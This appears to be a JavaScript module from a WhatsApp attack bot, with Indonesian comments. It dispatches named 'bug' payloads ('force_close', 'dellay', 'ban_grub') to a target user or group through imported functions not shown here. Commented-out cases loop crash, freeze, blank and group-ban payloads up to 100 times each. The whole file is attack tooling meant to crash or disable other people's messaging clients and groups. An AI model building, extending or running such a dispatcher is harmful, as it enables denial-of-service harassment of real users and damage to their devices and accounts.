const bugs = require('./bugs');
const { sleep } = require('../utils/helper'); // dipakai lagi saat payload arsip diaktifkan

// AKTIF: hanya force_close. Semua payload lain diarsipkan di bawah dan
// tidak bisa dipanggil lewat API sampai komentarnya dibuka kembali.
const SUPPORTED_PAYLOADS = [
  'force_close_v1',
  'force_close',
  'dellay',
  'ban_grub',

  // =====================================================================
  // ARSIP PAYLOAD — buka komentar untuk mengaktifkan kembali.
  // =====================================================================
  // 'hai',
  // 'crsh',
  // 'invis',
  // 'ban_group',
  // 'bannido',
  // 'freeze',
  // 'delay',
  // 'crash',
  // 'blank',
  // 'andro'
];

function payloadCount(result) {
  if (typeof result === 'number' && Number.isFinite(result)) return result;
  if (result && Number.isFinite(result.count)) return result.count;
  return 0;
}

async function sendBugPayload(sock, bug, targetJid) {
  const summary = { bug, actions: 0, iterations: 0 };

  const runOnce = async (fn) => {
    const result = await fn();
    summary.actions += payloadCount(result);
    summary.iterations++;
    return result;
  };

  switch (bug) {
    case "force_close_v1":
      // Payload FORCE CLOSE V1 menjalankan Knzcaraousel (target pribadi).
      await runOnce(() => bugs.Knzcaraousel(sock, targetJid));
      break;
    case "force_close":
      // Payload FORCE CLOSE V2 menjalankan efci (50 relay).
      await runOnce(() => bugs.efci(sock, targetJid));
      break;
    case "dellay":
      // Payload DELLAY menjalankan awh (1 relay).
      await runOnce(() => bugs.awh(sock, targetJid));
      break;
    case "ban_grub":
      // Payload BAN GRUB menjalankan bangroup (target grup).
      await runOnce(() => bugs.bangroup(sock, targetJid));
      break;

    // =====================================================================
    // ARSIP PAYLOAD — logika asli tetap disimpan.
    // Buka komentar case + pastikan ID-nya juga dibuka di SUPPORTED_PAYLOADS
    // dan daftar BUGS pada src/config/constants.js.
    // =====================================================================
    // case "hai":
    //   await runOnce(() => bugs.sendHai(sock, targetJid));
    //   break;
    // case "crsh":
    //   // Versi asli CRASH HOME: crlNezFlow 50x loop.
    //   for (let i = 0; i < 50; i++) {
    //     await runOnce(() => bugs.crlNezFlow(sock, targetJid));
    //     await sleep(100);
    //   }
    //   break;
    // case "invis":
    //   for (let i = 0; i < 100; i++) {
    //     await runOnce(() => bugs.hu2n7sh(sock, targetJid));
    //     await sleep(100);
    //   }
    //   break;
    // case "ban_group":
    //   for (let i = 0; i < 100; i++) {
    //     await runOnce(() => bugs.banngb1(sock, targetJid));
    //     await sleep(100);
    //   }
    //   break;
    // case "bannido":
    //   for (let i = 0; i < 100; i++) {
    //     await runOnce(() => bugs.groupBanss(sock, targetJid));
    //     await sleep(100);
    //   }
    //   break;
    // case "freeze":
    //   for (let i = 0; i < 100; i++) {
    //     await runOnce(() => bugs.rorrr(sock, targetJid));
    //     await sleep(100);
    //   }
    //   break;
    // case "delay":
    //   for (let i = 0; i < 100; i++) {
    //     await runOnce(() => bugs.imagedelay(sock, targetJid));
    //     await sleep(100);
    //   }
    //   break;
    // case "crash":
    //   for (let i = 0; i < 100; i++) {
    //     await runOnce(() => bugs.ForceVideo(sock, targetJid));
    //     await sleep(100);
    //   }
    //   break;
    // case "blank":
    //   for (let i = 0; i < 100; i++) {
    //     await runOnce(() => bugs.CosmicTr4sh(sock, targetJid));
    //     await sleep(100);
    //   }
    //   break;
    // case "andro":
    //   for (let i = 0; i < 100; i++) {
    //     await runOnce(() => bugs.SelatanArea(sock, targetJid));
    //     await sleep(100);
    //   }
    //   break;

    default:
      // Jangan diam-diam dianggap sukses: payload tak dikenal harus gagal jelas.
      throw new Error(`Payload tidak dikenal: '${bug}'`);
  }

  if (summary.actions <= 0) {
    throw new Error(`Payload '${bug}' tidak menghasilkan aksi terkirim`);
  }

  return summary;
}

module.exports = {
  sendBugPayload,
  SUPPORTED_PAYLOADS,
  ...bugs
};
